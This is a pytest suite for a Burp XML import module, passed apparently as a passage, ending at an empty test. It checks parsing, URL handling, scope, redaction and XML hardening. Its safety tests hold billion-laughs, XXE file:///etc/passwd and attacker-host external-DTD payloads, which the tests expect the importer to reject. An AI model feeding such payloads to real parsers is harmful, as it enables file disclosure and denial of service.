"""Burp XML importer: items, issues, XML safety, redaction, scope, limits."""
import base64
import builtins
import json
import socket
import time
from xml.sax.saxutils import escape, quoteattr

import pytest

from raven.importers import ImportError_, ImportedRequest, ImportResult
from raven.importers import burp_xml as bx
from raven.importers.burp_xml import (
    BurpIssue,
    burp_summary,
    detect_burp_format,
    import_burp_issues,
    import_burp_items,
)
from raven.scope import Scope

# Credential-shaped test values are assembled from pieces on purpose.
API_KEY = "sk_" "live_" + "9aB8cD7eF6" * 3
BEARER = "tok-" + "Q7w8E9r0T1y2" * 3
SESSION = "s3ss10n" + "Zx9Kq4" * 4
PASSWORD = "hunter2-very-secret-pass"
SECRETS = (API_KEY, BEARER, SESSION, PASSWORD)

BURP_DTD = """<!DOCTYPE items [
<!ELEMENT items (item*)>
<!ATTLIST items burpVersion CDATA "">
<!ATTLIST items exportTime CDATA "">
<!ELEMENT item (time, url, host, port, protocol, method, path, extension, request, status, responselength, mimetype, response, comment)>
<!ELEMENT time (#PCDATA)>
<!ELEMENT host (#PCDATA)>
<!ATTLIST host ip CDATA "">
<!ELEMENT request (#PCDATA)>
<!ATTLIST request base64 (true|false) "false">
]>
"""


def b64(data):
    if isinstance(data, str):
        data = data.encode("utf-8")
    return base64.b64encode(data).decode("ascii")


def raw_request(method="GET", target="/", headers=(("Host", "app.example.com"),), body="",
                eol="\r\n", version="HTTP/1.1"):
    lines = [f"{method} {target} {version}"] + [f"{k}: {v}" for k, v in headers]
    return eol.join(lines) + eol + eol + body


def raw_response(status="200 OK", headers=(("Content-Type", "application/json"),), body="{}",
                 eol="\r\n"):
    lines = [f"HTTP/1.1 {status}"] + [f"{k}: {v}" for k, v in headers]
    return eol.join(lines) + eol + eol + body


def payload(tag, data, encode):
    if data is None:
        return ""
    if encode:
        return f'<{tag} base64="true"><![CDATA[{b64(data)}]]></{tag}>'
    return f'<{tag} base64="false"><![CDATA[{data}]]></{tag}>'


def item(request="", response=None, *, host="app.example.com", ip="203.0.113.10", port="443",
         protocol="https", method="GET", path="/", url=None, status="200", mimetype="JSON",
         comment="", encode=True, extra=""):
    if request == "":
        request = raw_request(method, path or "/")
    parts = ["<item>", "<time>Mon Jan 01 10:00:00 UTC 2024</time>"]
    if url is not None:
        parts.append(f"<url><![CDATA[{url}]]></url>")
    if host is not None:
        parts.append(f"<host ip={quoteattr(ip)}>{escape(host)}</host>")
    if port is not None:
        parts.append(f"<port>{escape(port)}</port>")
    if protocol is not None:
        parts.append(f"<protocol>{escape(protocol)}</protocol>")
    if method is not None:
        parts.append(f"<method><![CDATA[{method}]]></method>")
    if path is not None:
        parts.append(f"<path><![CDATA[{path}]]></path>")
    parts.append("<extension>null</extension>")
    parts.append(payload("request", request, encode))
    if status is not None:
        parts.append(f"<status>{escape(status)}</status>")
    parts.append("<responselength>2</responselength>")
    parts.append(f"<mimetype>{escape(mimetype)}</mimetype>")
    parts.append(payload("response", response, encode))
    parts.append(f"<comment><![CDATA[{comment}]]></comment>")
    parts.append(extra)
    parts.append("</item>")
    return "".join(parts)


def items_doc(*items, version="2024.1.1", prolog='<?xml version="1.0"?>\n'):
    return (f'{prolog}<items burpVersion="{version}" exportTime="Mon Jan 01 10:00:00 UTC 2024">'
            + "".join(items) + "</items>")


def issue(*, name="Cross-site scripting (reflected)", host="https://app.example.com",
          ip="203.0.113.10", path="/search", location="/search [q parameter]",
          severity="High", confidence="Certain", background="<p>Background text.</p>",
          remediation="<p>Encode output.</p>", detail="<p>Detail text.</p>", pairs=(), extra=""):
    parts = ["<issue>", "<serialNumber>123456789</serialNumber>", "<type>2097920</type>",
             f"<name><![CDATA[{name}]]></name>",
             f"<host ip={quoteattr(ip)}>{escape(host)}</host>",
             f"<path><![CDATA[{path}]]></path>",
             f"<location><![CDATA[{location}]]></location>",
             f"<severity>{escape(severity)}</severity>",
             f"<confidence>{escape(confidence)}</confidence>",
             f"<issueBackground><![CDATA[{background}]]></issueBackground>",
             f"<remediationBackground><![CDATA[{remediation}]]></remediationBackground>",
             f"<issueDetail><![CDATA[{detail}]]></issueDetail>"]
    for request, response in pairs:
        parts.append("<requestresponse>"
                     f'<request method="POST" base64="true"><![CDATA[{b64(request)}]]></request>'
                     f'<response base64="true"><![CDATA[{b64(response)}]]></response>'
                     "<responseRedirected>false</responseRedirected></requestresponse>")
    parts.append(extra)
    parts.append("</issue>")
    return "".join(parts)


def issues_doc(*issues):
    return ('<?xml version="1.0"?>\n<issues burpVersion="2024.1.1" exportTime="x">'
            + "".join(issues) + "</issues>")


def one(doc, **kwargs):
    result = import_burp_items(doc, **kwargs)
    assert len(result.requests) == 1, result.skipped
    return result.requests[0]


# --------------------------------------------------------------------------- #
# Items: normal cases
# --------------------------------------------------------------------------- #

def test_basic_item_is_decoded_into_a_request_with_its_response():
    request = raw_request("POST", "/api/login?next=%2F", headers=(
        ("Host", "app.example.com"), ("Content-Type", "application/json")), body='{"user":"a"}')
    doc = items_doc(item(request, raw_response(body='{"ok":true}'), method="POST",
                         path="/api/login?next=%2F"))
    result = import_burp_items(doc)
    assert isinstance(result, ImportResult) and result.source == "burp"
    r = result.requests[0]
    assert isinstance(r, ImportedRequest)
    assert (r.method, r.url) == ("POST", "https://app.example.com/api/login?next=%2F")
    assert r.headers == {"Host": "app.example.com", "Content-Type": "application/json"}
    assert r.body == '{"user":"a"}'
    assert r.source == "burp" and r.name == "POST /api/login"
    assert r.response_status == 200
    assert r.response_headers == {"Content-Type": "application/json"}
    assert r.response_body == '{"ok":true}'


def test_unencoded_request_and_response_are_read_from_cdata():
    doc = items_doc(item(raw_request("GET", "/plain"), raw_response(body="hello"),
                         path="/plain", encode=False))
    r = one(doc)
    assert r.url == "https://app.example.com/plain"
    assert r.headers["Host"] == "app.example.com" and r.response_body == "hello"


def test_lf_only_line_endings_are_tolerated():
    request = raw_request("PUT", "/lf", headers=(("Host", "app.example.com"), ("X-A", "1")),
                          body="a=1", eol="\n")
    r = one(items_doc(item(request, raw_response(body="ok", eol="\n"), method="PUT", path="/lf")))
    assert r.method == "PUT" and r.headers["X-A"] == "1" and r.body == "a=1"
    assert r.response_status == 200 and r.response_body == "ok"


def test_body_is_split_on_the_first_blank_line_only():
    body = "line one\r\n\r\nline two\r\n\r\nline three"
    r = one(items_doc(item(raw_request("POST", "/b", body=body), method="POST", path="/b")))
    assert r.body == body
    assert list(r.headers) == ["Host"]


def test_request_without_body_has_none_body():
    assert one(items_doc(item())).body is None


@pytest.mark.parametrize("protocol, port, expected", [
    ("https", "443", "https://app.example.com/x"),
    ("http", "80", "http://app.example.com/x"),
    ("https", "8443", "https://app.example.com:8443/x"),
    ("http", "8080", "http://app.example.com:8080/x"),
    ("http", "443", "http://app.example.com:443/x"),
    ("HTTPS", "", "https://app.example.com/x"),
])
def test_url_is_rebuilt_with_default_ports_omitted(protocol, port, expected):
    assert one(items_doc(item(protocol=protocol, port=port, path="/x"))).url == expected


def test_url_keeps_query_and_encodes_unsafe_path_characters():
    r = one(items_doc(item(path='/a b/<x>?q="1"&r=\\')))
    assert r.url == "https://app.example.com/a%20b/%3Cx%3E?q=%221%22&r=%5C"


def test_ipv6_host_is_bracketed():
    r = one(items_doc(item(host="::1", ip="::1", protocol="http", port="8080", path="/v6")))
    assert r.url == "http://[::1]:8080/v6"


def test_host_is_lowercased_and_trailing_dot_removed():
    assert one(items_doc(item(host="App.Example.COM."))).url == "https://app.example.com/"


def test_method_comes_from_the_raw_request_line():
    r = one(items_doc(item(raw_request("delete", "/thing"), method="GET", path="/thing")))
    assert r.method == "DELETE"


def test_missing_raw_request_falls_back_to_the_item_fields():
    r = one(items_doc(item(None, method="patch", path="/only-fields")))
    assert (r.method, r.url, r.headers, r.body) == (
        "PATCH", "https://app.example.com/only-fields", {}, None)
    assert "raw-request:missing" in r.tags


def test_invalid_base64_request_is_flagged_not_fatal():
    broken = item().replace(b64(raw_request("GET", "/")), "!!!not-base64!!!")
    r = one(items_doc(broken))
    assert r.method == "GET" and "raw-request:invalid-base64" in r.tags


def test_request_target_is_used_when_the_path_element_is_absent():
    r = one(items_doc(item(raw_request("GET", "/from-target?x=1"), path=None)))
    assert r.url == "https://app.example.com/from-target?x=1"


def test_absolute_form_target_contributes_only_path_and_query():
    request = raw_request("GET", "http://other.example.net/abs?y=2")
    r = one(items_doc(item(request, path=None)))
    assert r.url == "https://app.example.com/abs?y=2"


def test_url_element_is_the_fallback_when_host_is_unusable():
    doc = items_doc(item(host="bad host name", url="https://fallback.example.com:443/p?q=1"))
    assert one(doc).url == "https://fallback.example.com/p?q=1"


def test_item_without_any_usable_url_is_skipped_with_a_reason():
    result = import_burp_items(items_doc(item(host=None, protocol="ftp"), item(path="/ok")))
    assert [r.url for r in result.requests] == ["https://app.example.com/ok"]
    assert result.skipped == [{"item": "item 1", "reason": "no usable URL"}]


@pytest.mark.parametrize("port", ["0", "70000", "44a3", "-1", "999999"])
def test_invalid_port_skips_the_item(port):
    result = import_burp_items(items_doc(item(port=port)))
    assert not result.requests and result.skipped[0]["reason"] == "no usable URL"


def test_item_without_a_usable_method_is_skipped():
    result = import_burp_items(items_doc(item(None, method="G E T")))
    assert not result.requests
    assert result.skipped[0]["reason"] == "no usable HTTP method"


def test_http2_request_line_is_accepted():
    r = one(items_doc(item(raw_request("GET", "/h2", version="HTTP/2"), path="/h2")))
    assert (r.method, r.url) == ("GET", "https://app.example.com/h2")


def test_comment_and_mimetype_are_carried_as_tags():
    r = one(items_doc(item(mimetype="HTML", comment="check  the\nredirect")))
    assert "mimetype:HTML" in r.tags and "comment:check the redirect" in r.tags


def test_empty_comment_and_mimetype_add_no_tags():
    assert one(items_doc(item(mimetype="", comment=""))).tags == ()


def test_status_line_wins_over_status_element_and_element_is_the_fallback():
    with_line = one(items_doc(item(response=raw_response("404 Not Found"), status="200")))
    assert with_line.response_status == 404
    without = one(items_doc(item(response=None, status="302")))
    assert without.response_status == 302 and without.response_body is None
    assert one(items_doc(item(response=None, status="abc"))).response_status is None


def test_include_responses_false_keeps_only_the_status_code():
    response = raw_response("500 Oops", headers=(("Set-Cookie", f"sid={SESSION}"),), body="boom")
    r = one(items_doc(item(response=response, status="500")), include_responses=False)
    assert r.response_status == 500
    assert r.response_headers == {} and r.response_body is None


def test_malformed_response_is_flagged():
    r = one(items_doc(item(response="this is not http", status="200")))
    assert r.response_status == 200 and r.response_headers == {}
    assert "raw-response:malformed" in r.tags


def test_repeated_headers_are_joined_deterministically():
    request = raw_request(headers=(("Host", "app.example.com"), ("Accept", "a/b"),
                                   ("accept", "c/d"), ("Cookie", "a=1"), ("cookie", "b=2")))
    response = raw_response(headers=(("Set-Cookie", "a=1; Path=/"), ("Set-Cookie", "b=2")))
    r = one(items_doc(item(request, response)))
    assert r.headers == {"Host": "app.example.com", "Accept": "a/b, c/d", "Cookie": "a=1; b=2"}
    assert r.response_headers == {"Set-Cookie": "a=1; Path=/\nb=2"}


def test_folded_and_malformed_header_lines():
    raw = ("GET / HTTP/1.1\r\nHost: app.example.com\r\nX-Long: first\r\n  second\r\n"
           "no colon here\r\nBad Name: x\r\nX-Ok: yes\r\n\r\n")
    r = one(items_doc(item(raw)))
    assert r.headers == {"Host": "app.example.com", "X-Long": "first second", "X-Ok": "yes"}
    assert "request-headers:malformed" in r.tags


def test_header_values_lose_control_characters():
    raw = "GET / HTTP/1.1\r\nHost: app.example.com\r\nX-C: a\x00b\x1bc\r\n\r\n"
    assert one(items_doc(item(raw))).headers["X-C"] == "abc"


def test_header_count_is_capped():
    headers = [("Host", "app.example.com")] + [(f"X-{i}", "v") for i in range(1000)]
    r = one(items_doc(item(raw_request(headers=headers))))
    assert len(r.headers) == bx.MAX_HEADERS


def test_binary_response_body_is_described_not_embedded():
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4
    response = b"HTTP/1.1 200 OK\r\nContent-Type: image/png\r\n\r\n" + png
    r = one(items_doc(item(response=response, mimetype="PNG")))
    assert r.response_body.startswith("[binary body omitted: 1032 bytes, content-type image/png")
    assert "sha256 " in r.response_body and "\x89" not in r.response_body
    assert "response-body:binary" in r.tags


def test_binary_data_without_a_content_type_is_detected():
    request = b"POST /up HTTP/1.1\r\nHost: app.example.com\r\n\r\n" + bytes(range(256)) * 2
    r = one(items_doc(item(request, method="POST", path="/up")))
    assert r.body.startswith("[binary body omitted: 512 bytes, content-type unknown")
    assert "request-body:binary" in r.tags


def test_compressed_body_is_described_and_never_inflated():
    response = raw_response(headers=(("Content-Type", "text/html"), ("Content-Encoding", "gzip")),
                            body="pretend-gzip")
    r = one(items_doc(item(response=response)))
    assert "content-encoding gzip" in r.response_body and "pretend-gzip" not in r.response_body


def test_declared_latin1_body_is_decoded():
    response = (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain; charset=ISO-8859-1\r\n\r\n"
                + "caf\u00e9".encode("latin-1"))
    assert one(items_doc(item(response=response))).response_body == "caf\u00e9"


def test_utf8_body_is_decoded():
    text = "\u0645\u0631\u062d\u0628\u0627"
    response = raw_response(headers=(("Content-Type", "text/plain"),), body=text)
    assert one(items_doc(item(response=response))).response_body == text


def test_bodies_are_cut_at_max_body_chars():
    doc = items_doc(item(raw_request("POST", "/big", body="q" * 500),
                         raw_response(headers=(("Content-Type", "text/plain"),), body="r" * 500),
                         method="POST", path="/big"))
    r = one(doc, max_body_chars=100)
    assert r.body == "q" * 100 and r.response_body == "r" * 100
    assert {"request-body:truncated", "response-body:truncated"} <= set(r.tags)
    untouched = one(doc)
    assert len(untouched.body) == 500 and "request-body:truncated" not in untouched.tags


def test_max_body_chars_zero_keeps_no_body_text():
    r = one(items_doc(item(raw_request("POST", "/z", body="secret-ish"), method="POST", path="/z")),
            max_body_chars=0)
    assert r.body == "" and "request-body:truncated" in r.tags


@pytest.mark.parametrize("value", [-1, 1.5, "10", None, True])
def test_invalid_max_body_chars_is_a_value_error(value):
    with pytest.raises(ValueError):
        import_burp_items(items_doc(item()), max_body_chars=value)


def test_meta_reports_version_counts_and_host_addresses():
    doc = items_doc(item(), item(host="b.example.com", ip="198.51.100.7"), item(ip="not-an-ip",
                    host="c.example.com"), version="2023.12.1")
    result = import_burp_items(doc)
    assert result.meta["format"] == "items" and result.meta["burp_version"] == "2023.12.1"
    assert result.meta["items"] == 3 and result.meta["truncated"] is False
    assert result.meta["hosts"] == {"app.example.com": "203.0.113.10",
                                    "b.example.com": "198.51.100.7"}


def test_empty_items_document_imports_nothing():
    result = import_burp_items('<items burpVersion="1"></items>')
    assert result.requests == [] and result.skipped == [] and result.meta["items"] == 0


def test_unknown_children_and_non_item_elements_are_ignored():
    doc = items_doc("<note>x</note>", item(extra="<future><deep>1</deep></future>"), "<item/>")
    result = import_burp_items(doc)
    assert len(result.requests) == 1
    assert result.skipped == [{"item": "item 2", "reason": "no usable URL"}]


def test_item_cap_stops_reading_and_warns(monkeypatch):
    monkeypatch.setattr(bx, "MAX_BURP_ITEMS", 3)
    result = import_burp_items(items_doc(*[item(path=f"/{i}") for i in range(10)]))
    assert len(result.requests) == 3 and result.meta["truncated"] is True
    assert len(result.warnings) == 1 and "item limit" in result.warnings[0]


def test_output_is_deterministic():
    doc = items_doc(*[item(raw_request("POST", f"/p{i}", body="x=1"), raw_response(), method="POST",
                           path=f"/p{i}", comment="c") for i in range(5)])
    first = import_burp_items(doc)
    second = import_burp_items(doc)
    assert [r.to_dict() for r in first.requests] == [r.to_dict() for r in second.requests]
    assert [r.tags for r in first.requests] == [r.tags for r in second.requests]
    assert first.meta == second.meta and burp_summary(first) == burp_summary(second)


# --------------------------------------------------------------------------- #
# Items: scope and redaction
# --------------------------------------------------------------------------- #

def test_out_of_scope_items_are_skipped_with_a_reason():
    scope = Scope(include=["*.example.com"], exclude=["admin.example.com"], ports=[443])
    doc = items_doc(item(path="/in"), item(host="admin.example.com", path="/admin"),
                    item(host="evil.test", path="/x"), item(protocol="http", port="80", path="/p"))
    result = import_burp_items(doc, scope=scope)
    assert [r.url for r in result.requests] == ["https://app.example.com/in"]
    assert [s["reason"] for s in result.skipped] == ["out of scope"] * 3
    assert result.skipped[0]["item"] == "item 2: GET https://admin.example.com/admin"


def test_skip_labels_never_carry_the_query_string():
    scope = Scope(include=["app.example.com"], exclude=[], ports=[443])
    doc = items_doc(item(host="other.example.org", path=f"/cb?access_token={BEARER}"))
    result = import_burp_items(doc, scope=scope)
    assert result.skipped[0]["item"] == "item 1: GET https://other.example.org/cb"
    assert BEARER not in json.dumps(result.skipped)


def test_secrets_are_redacted_in_serialised_output_and_summary():
    request = raw_request("POST", "/login", headers=(
        ("Host", "app.example.com"), ("Authorization", f"Bearer {BEARER}"),
        ("Cookie", f"session={SESSION}"), ("X-API-Key", API_KEY)), body="a=1")
    response = raw_response(headers=(("Set-Cookie", f"session={SESSION}; HttpOnly"),))
    result = import_burp_items(items_doc(item(request, response, method="POST", path="/login",
                                              comment=f"used password={PASSWORD} here")))
    r = result.requests[0]
    # The replayable request keeps its headers; every display form is masked.
    assert r.headers["Authorization"] == f"Bearer {BEARER}"
    blob = json.dumps([r.to_dict(), list(r.tags), result.skipped, result.warnings, result.meta,
                       result.summary(), burp_summary(result)])
    for secret in SECRETS:
        assert secret not in blob
    assert r.to_dict()["headers"]["Authorization"] == "[redacted]"
    assert any(tag.startswith("comment:used password=") for tag in r.tags)


# --------------------------------------------------------------------------- #
# Input forms and encodings
# --------------------------------------------------------------------------- #

def test_bytes_input_utf8_with_and_without_bom():
    doc = items_doc(item(path="/bytes"))
    assert one(doc.encode("utf-8")).url == "https://app.example.com/bytes"
    assert one(b"\xef\xbb\xbf" + doc.encode("utf-8")).url == "https://app.example.com/bytes"
    assert one(bytearray(doc.encode("utf-8"))).url == "https://app.example.com/bytes"


def test_utf16_bytes_with_bom_are_decoded():
    doc = items_doc(item(path="/wide"), prolog='<?xml version="1.0" encoding="UTF-16"?>')
    assert one(doc.encode("utf-16")).url == "https://app.example.com/wide"


def test_declared_latin1_document_bytes_are_decoded():
    doc = items_doc(item(comment="caf\u00e9"), prolog='<?xml version="1.0" encoding="ISO-8859-1"?>')
    assert "comment:caf\u00e9" in one(doc.encode("latin-1")).tags


def test_unsupported_declared_encoding_in_bytes_is_refused():
    doc = b'<?xml version="1.0" encoding="cp037"?><items burpVersion="1"></items>'
    with pytest.raises(ImportError_, match="unsupported XML encoding"):
        import_burp_items(doc)


@pytest.mark.parametrize("before, after", [(0, 0), (0, 400), (0, 3000), (300, 0), (3000, 0)])
def test_declared_encoding_cannot_redirect_the_parser(before, after):
    # Under EBCDIC these ASCII bytes would read differently; the parser stays on UTF-8
    # however the declaration is padded past the places where it is inspected.
    declaration = f'<?xml version="1.0"{" " * before} encoding="cp037"{" " * after}?>'
    doc = declaration + items_doc(item(path="/LZ"), prolog="")
    assert one(doc).url == "https://app.example.com/LZ"
    try:
        result = import_burp_items(doc.encode("ascii"))
    except ImportError_:
        return
    assert [r.url for r in result.requests] == ["https://app.example.com/LZ"]


def test_doctype_smuggled_in_another_encoding_is_never_interpreted():
    hidden = '<!DOCTYPE items [<!ENTITY a "b">]><items burpVersion="1"></items>'.encode("cp037")
    for padding in (0, 300, 3000):
        declaration = f'<?xml version="1.0"{" " * padding} encoding="cp037"?>'
        for prefix in (declaration.encode("ascii"), declaration.encode("cp037")):
            with pytest.raises(ImportError_):
                import_burp_items(prefix + hidden)


def test_wrong_input_type_and_empty_input_are_refused():
    for bad in (None, 123, ["<items/>"], {"a": 1}):
        with pytest.raises(ImportError_):
            import_burp_items(bad)
    for empty in ("", "   \n\t", b""):
        with pytest.raises(ImportError_, match="empty"):
            import_burp_items(empty)


# --------------------------------------------------------------------------- #
# XML safety
# --------------------------------------------------------------------------- #

BILLION_LAUGHS = """<?xml version="1.0"?>
<!DOCTYPE items [
<!ENTITY a "ha">
<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
<!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">
<!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;">
<!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;">
<!ENTITY g "&f;&f;&f;&f;&f;&f;&f;&f;&f;&f;">
<!ENTITY h "&g;&g;&g;&g;&g;&g;&g;&g;&g;&g;">
]>
<items burpVersion="1"><item><comment>&h;</comment></item></items>"""

EXTERNAL_ENTITY = """<?xml version="1.0"?>
<!DOCTYPE items [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<items burpVersion="1"><item><url>&xxe;</url><comment>&xxe;</comment></item></items>"""

EXTERNAL_DTD = """<?xml version="1.0"?>
<!DOCTYPE items SYSTEM "http://attacker.invalid/evil.dtd">
<items burpVersion="1"></items>"""

PARAMETER_ENTITY = """<?xml version="1.0"?>
<!DOCTYPE items [<!ENTITY % ext SYSTEM "http://attacker.invalid/x.dtd"> %ext;]>
<items burpVersion="1"></items>"""


@pytest.fixture
def no_io(monkeypatch):
    """Fail the test if the importer touches the filesystem or the network."""
    def forbidden(*args, **kwargs):
        raise AssertionError("importer attempted I/O")
    monkeypatch.setattr(builtins, "open", forbidden)
    monkeypatch.setattr(socket, "socket", forbidden)
    monkeypatch.setattr(socket, "create_connection", forbidden)
    monkeypatch.setattr(socket, "getaddrinfo", forbidden)


@pytest.mark.parametrize("allow", [False, True])
def test_entity_expansion_document_is_rejected_quickly(allow, no_io):
    started = time.perf_counter()
    with pytest.raises(ImportError_, match="DOCTYPE|ENTITY"):
        import_burp_items(BILLION_LAUGHS, allow_burp_dtd=allow)
    assert time.perf_counter() - started < 1.0


@pytest.mark.parametrize("allow", [False, True])
@pytest.mark.parametrize("doc", [EXTERNAL_ENTITY, EXTERNAL_DTD, PARAMETER_ENTITY],
                         ids=["external-entity", "external-dtd", "parameter-entity"])
def test_external_entity_documents_are_rejected_without_io(doc, allow, no_io):
    with pytest.raises(ImportError_, match="DOCTYPE|ENTITY"):
        import_burp_items(doc, allow_burp_dtd=allow)
    with pytest.raises(ImportError_, match="DOCTYPE|ENTITY"):
        import_burp_issues(doc.replace("items", "issues"), allow_burp_dtd=allow)


@pytest.mark.parametrize("declaration", [
    "<!DOCTYPE items>", "<!doctype items>", "<!DocType items []>", "<! DOCTYPE items>",
    '<!DOCTYPE items [<!entity x "y">]>', "<!DOCTYPE html>",
])
def test_any_doctype_spelling_is_rejected(declaration):
    with pytest.raises(ImportError_, match="DOCTYPE"):
        import_burp_items(f'<?xml version="1.0"?>{declaration}<items burpVersion="1"></items>')


def test_entity_declaration_deep_in_the_text_is_rejected():
    filler = "".join(item(path=f"/{i}") for i in range(400))
    assert len(filler) > bx.PREFIX_SCAN_CHARS
    doc = items_doc(filler + '<!ENTITY late "x">')
    with pytest.raises(ImportError_, match="ENTITY"):
        import_burp_items(doc)


def test_doctype_in_utf16_bytes_is_still_seen():
    with pytest.raises(ImportError_, match="DOCTYPE"):
        import_burp_items(EXTERNAL_ENTITY.encode("utf-16"))
    with pytest.raises(ImportError_):
        import_burp_items(EXTERNAL_ENTITY.encode("utf-16-le"))  # no BOM: unreadable, refused


def test_doctype_inside_an_unencoded_body_is_rejected_as_documented():
    response = raw_response(headers=(("Content-Type", "text/html"),), body="<!DOCTYPE html><p>x</p>")
    with pytest.raises(ImportError_, match="DOCTYPE"):
        import_burp_items(items_doc(item(response=response, encode=False)))
    # The same traffic exported with Base64 encoding imports normally.
    assert one(items_doc(item(response=response))).response_body == "<!DOCTYPE html><p>x</p>"


def test_genuine_burp_dtd_is_refused_by_default_and_accepted_on_request():
    doc = '<?xml version="1.0"?>\n' + BURP_DTD + items_doc(item(path="/real"), prolog="")
    with pytest.raises(ImportError_, match="allow_burp_dtd"):
        import_burp_items(doc)
    assert one(doc, allow_burp_dtd=True).url == "https://app.example.com/real"
    assert one(doc.encode("utf-8"), allow_burp_dtd=True).url == "https://app.example.com/real"


def test_issues_dtd_is_accepted_on_request():
    dtd = BURP_DTD.replace("DOCTYPE items", "DOCTYPE issues")
    doc = '<?xml version="1.0"?>\n' + dtd + issues_doc(issue()).split("\n", 1)[1]
    with pytest.raises(ImportError_, match="DOCTYPE"):
        import_burp_issues(doc)
    assert len(import_burp_issues(doc, allow_burp_dtd=True)) == 1


@pytest.mark.parametrize("dtd", [
    '<!DOCTYPE items [<!ELEMENT items (item*)><!ENTITY a "b">]>',
    '<!DOCTYPE items [<!ELEMENT items (item*)> %pe; ]>',
    '<!DOCTYPE items SYSTEM "x.dtd" [<!ELEMENT items (item*)>]>',
    '<!DOCTYPE items PUBLIC "-//x" "x.dtd">',
    '<!DOCTYPE other [<!ELEMENT other (item*)>]>',
    '<!DOCTYPE items [<!ELEMENT items (item*)>]><!DOCTYPE items [<!ELEMENT items (item*)>]>',
    '<!DOCTYPE items [<!NOTATION n SYSTEM "x">]>',
    '<!DOCTYPE items [<!ATTLIST items a CDATA "&x;">]>',
    '<!DOCTYPE items [<!ELEMENT items (item*)>',
])
def test_allow_burp_dtd_admits_nothing_but_element_declarations(dtd):
    doc = f'<?xml version="1.0"?>\n{dtd}\n<items burpVersion="1"></items>'
    with pytest.raises(ImportError_):
        import_burp_items(doc, allow_burp_dtd=True)


def test_burp_shaped_dtd_after_the_root_started_is_not_stripped():
    doc = ('<items burpVersion="1"><!DOCTYPE items [<!ELEMENT items (item*)>]>'
           + item() + "</items>")
    with pytest.raises(ImportError_, match="DOCTYPE"):
        import_burp_items(doc, allow_burp_dtd=True)


def test_undefined_entity_reference_is_a_clean_error():
    with pytest.raises(ImportError_, match="malformed XML"):
        import_burp_items('<items burpVersion="1"><item><comment>&xxe;</comment></item></items>')


@pytest.mark.parametrize("doc", [
    "<items><item><url>x</url>",
    "<items></item></items>",
    "<items/><items/>",
    "not xml at all",
    "{\"json\": true}",
    "<items burpVersion=1></items>",
    "<items>\x00</items>",
    "<items>\x0b</items>",
    "<?xml version=\"1.0\"?>",
    " <?xml version=\"1.0\"?><items/>",
])
def test_malformed_xml_raises_import_error(doc):
    with pytest.raises(ImportError_):
        import_burp_items(doc)
    with pytest.raises(ImportError_):
        import_burp_issues(doc.replace("items", "issues"))


def test_lone_surrogate_in_text_input_is_handled_cleanly():
    doc = items_doc(item(comment="a\ud800b", path="/s"))
    assert one(doc).url == "https://app.example.com/s"


def test_malformed_tail_fails_the_whole_import():
    with pytest.raises(ImportError_, match="malformed XML"):
        import_burp_items(items_doc(item(), item())[:-9] + "<oops>")


def test_wrong_root_element_is_refused():
    with pytest.raises(ImportError_, match="not a Burp items export"):
        import_burp_items(issues_doc(issue()))
    with pytest.raises(ImportError_, match="not a Burp issues export"):
        import_burp_issues(items_doc(item()))
    with pytest.raises(ImportError_, match="not a Burp items export"):
        import_burp_items('<items xmlns="urn:x" burpVersion="1"></items>')
    with pytest.raises(ImportError_, match="not a Burp items export"):
        import_burp_items("<html><body>hi</body></html>")


def test_size_cap_applies_to_text_and_bytes(monkeypatch):
    monkeypatch.setattr(bx, "MAX_BURP_CHARS", 1000)
    doc = items_doc(*[item(path=f"/{i}") for i in range(10)])
    assert len(doc) > 1000
    with pytest.raises(ImportError_, match="larger than"):
        import_burp_items(doc)
    with pytest.raises(ImportError_, match="larger than"):
        import_burp_issues(doc.encode("utf-8"))


def test_nesting_depth_is_capped():
    deep = "<a>" * 200 + "</a>" * 200
    with pytest.raises(ImportError_, match="nested deeper"):
        import_burp_items(f'<items burpVersion="1"><item>{deep}</item></items>')


def test_elements_per_record_are_capped():
    flood = "<x/>" * (bx.MAX_RECORD_ELEMENTS + 5)
    with pytest.raises(ImportError_, match="more than"):
        import_burp_items(f'<items burpVersion="1"><item>{flood}</item></items>')


def test_many_small_records_do_not_trip_the_per_record_cap():
    doc = items_doc("<junk><a/><b/></junk>" * (bx.MAX_RECORD_ELEMENTS + 50), item())
    assert len(import_burp_items(doc).requests) == 1


# --------------------------------------------------------------------------- #
# Issues
# --------------------------------------------------------------------------- #

def test_basic_issue_becomes_a_candidate_finding():
    found = import_burp_issues(issues_doc(issue()))
    assert len(found) == 1
    c = found[0]
    assert c["title"] == "Burp reported: Cross-site scripting (reflected)"
    assert c["name"] == "Cross-site scripting (reflected)"
    assert (c["host"], c["origin"], c["ip"]) == ("app.example.com", "https://app.example.com",
                                                 "203.0.113.10")
    assert c["path"] == "/search" and c["url"] == "https://app.example.com/search"
    assert c["location"] == "/search [q parameter]"
    assert (c["severity"], c["burp_severity"]) == ("high", "High")
    assert (c["confidence"], c["confidence_score"]) == ("certain", 0.9)
    assert (c["issue_type"], c["serial_number"]) == ("2097920", "123456789")
    assert c["background"] == "Background text." and c["detail"] == "Detail text."
    assert c["remediation_background"] == "Encode output."
    assert c["status"] == "candidate-imported" and c["source"] == "burp"
    assert c["evidence"] == {} and c["evidence_count"] == 0
    json.dumps(found)


@pytest.mark.parametrize("burp, raven", [
    ("High", "high"), ("Medium", "medium"), ("Low", "low"), ("Information", "info"),
    ("information", "info"), ("False positive", "info"), ("Critical", "high"),
    ("", "info"), ("<b>weird</b>", "info"),
])
def test_severity_is_mapped_to_review_priorities(burp, raven):
    c = import_burp_issues(issues_doc(issue(severity=burp)))[0]
    assert c["severity"] == raven and c["severity"] in ("info", "low", "medium", "high")


@pytest.mark.parametrize("burp, label, score", [
    ("Certain", "certain", 0.9), ("Firm", "firm", 0.7), ("Tentative", "tentative", 0.4),
    ("", "unknown", 0.3), ("Sure!", "unknown", 0.3),
])
def test_confidence_labels_and_scores(burp, label, score):
    c = import_burp_issues(issues_doc(issue(confidence=burp)))[0]
    assert (c["confidence"], c["confidence_score"]) == (label, score)


def test_titles_are_factual_and_never_claim_a_verdict():
